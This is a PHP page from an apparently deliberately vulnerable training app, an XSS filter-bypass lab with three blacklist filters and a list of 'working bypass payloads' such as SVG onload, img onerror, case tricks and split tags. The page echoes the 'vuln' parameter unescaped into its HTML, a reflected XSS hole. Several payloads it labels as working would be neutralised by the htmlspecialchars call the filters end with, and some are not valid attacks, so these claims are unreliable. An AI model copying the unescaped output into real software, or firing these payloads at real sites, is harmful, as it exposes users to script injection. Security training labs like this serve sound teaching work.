<?php
// DVPS - XSS Filter Bypass Lab
$vuln = $_GET['vuln'] ?? 'basic';
$input = $_GET['input'] ?? '';

$output = '';
$filtered = '';

// Security filters
function basic_xss_filter($input) {
    $filtered = $input;
    $filtered = str_replace(['<script>', '</script>'], '', $filtered);
    $filtered = str_replace(['onload=', 'onerror='], '', $filtered);
    $filtered = htmlspecialchars($filtered, ENT_QUOTES, 'UTF-8');
    return $filtered;
}

function advanced_xss_filter($input) {
    $filtered = $input;
    // Remove event handlers
    $filtered = preg_replace('/on\w+\s*=/i', '', $filtered);
    // Remove script tags
    $filtered = preg_replace('/<script\b[^>]*>(.*?)<\/script>/is', '', $filtered);
    // Remove javascript: protocol
    $filtered = preg_replace('/javascript:/i', '', $filtered);
    // HTML encode
    $filtered = htmlspecialchars($filtered, ENT_QUOTES, 'UTF-8');
    return $filtered;
}

function waf_xss_filter($input) {
    $filtered = $input;
    // Comprehensive blacklist
    $blacklist = [
        '/<script/i', '/<\/script>/i', '/javascript:/i', '/vbscript:/i', '/onload=/i',
        '/onerror=/i', '/onclick=/i', '/onmouseover=/i', '/eval\(/i', '/alert\(/i',
        '/document\./i', '/window\./i', '/location\./i', '/cookie/i'
    ];

    foreach ($blacklist as $pattern) {
        $filtered = preg_replace($pattern, '[BLOCKED]', $filtered);
    }

    // URL encode potentially dangerous characters
    $filtered = preg_replace_callback('/[<>"\']/', function($matches) {
        return urlencode($matches[0]);
    }, $filtered);

    return $filtered;
}

if ($input) {
    switch($vuln) {
        case 'basic':
            $filtered = basic_xss_filter($input);
            $output = "Filtered output: " . $filtered;
            break;

        case 'advanced':
            $filtered = advanced_xss_filter($input);
            $output = "Filtered output: " . $filtered;
            break;

        case 'waf':
            $filtered = waf_xss_filter($input);
            $output = "Filtered output: " . $filtered;
            break;
    }
}
?>
<!DOCTYPE html>
<html>
<head>
    <title>XSS Filter Bypass Lab - DVPS</title>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <link rel="stylesheet" href="../../style.css">

</head>
<body>
    <div class="container">
        <h1>🛡️ XSS Filter Bypass Lab</h1>
        <a href="../index.php">← Back to Protected Labs</a>

        <div class="vuln-type">
            <h3>Security Level: <?= ucfirst($vuln) ?> XSS Filter</h3>

            <div class="bypass-list">
                <h4>Advanced Bypass Techniques:</h4>
                <ul>
                    <li><strong>Case Manipulation:</strong> &lt;ScRiPt&gt;alert(1)&lt;/sCrIpT&gt;</li>
                    <li><strong>HTML Entities:</strong> &lt;script&amp;gt;alert(1)&lt;/script&amp;gt;</li>
                    <li><strong>Unicode/Normalization:</strong> &lt;ſcript&gt;alert(1)&lt;/ſcript&gt;</li>
                    <li><strong>Event Handler Variants:</strong> onLoad, ONERROR, OnClick</li>
                    <li><strong>Protocol Obfuscation:</strong> java&#x09;script:, jav&#x0A;ascript:</li>
                    <li><strong>String Concatenation:</strong> 'aler' + 't(1)'</li>
                    <li><strong>Template Literals:</strong> `${alert(1)}`</li>
                    <li><strong>SVG/MathML:</strong> &lt;svg onload=alert(1)&gt;</li>
                </ul>
            </div>
        </div>

        <div>
            <a href="?vuln=basic">Basic Filter</a> |
            <a href="?vuln=advanced">Advanced Filter</a> |
            <a href="?vuln=waf">WAF Protection</a>
        </div>

        <form method="GET">
            <input type="hidden" name="vuln" value="<?= $vuln ?>">
            XSS Payload: <input type="text" name="input" value="<?= htmlspecialchars($input) ?>" style="width: 100%;">
            <button type="submit">Test Filter</button>
        </form>

        <?php if ($output): ?>
            <div class="result">
                <strong><?= $output ?></strong>
            </div>

            <div class="test-area">
                <h4>Render Test:</h4>
                <div>
                    <?= $filtered ?>
                </div>
            </div>
        <?php endif; ?>

        <div class="vuln-type">
            <h4>Working Bypass Payloads:</h4>
            <textarea style="width: 100%; height: 200px; font-family: monospace;">
# Basic Filter Bypass:
"><img src=x onerror=alert(1)>
"><svg onload=alert(1)>
javascript:alert(1)

# Advanced Filter Bypass:
<img src=x onerror="alert(1)">
<svg><script>alert(1)</script></svg>
<math href="javascript:alert(1)">test</math>

# WAF Bypass:
<img src=x onerror="&#x61;lert(1)">
<scr<script>ipt>alert(1)</script>
<img src=x onerror="eval('al'+'ert(1)')">
<svg onload="alert`1`">
<details open ontoggle=alert(1)>

# Unicode Bypass:
<ſcript>alert(1)</ſcript>
<javascript:alert(1)>

# Case/Encoding Bypass:
<ScRiPt>alert(1)</ScRiPt>
%3Cscript%3Ealert(1)%3C/script%3E
            </textarea>
        </div>
    </div>
</body>
</html>
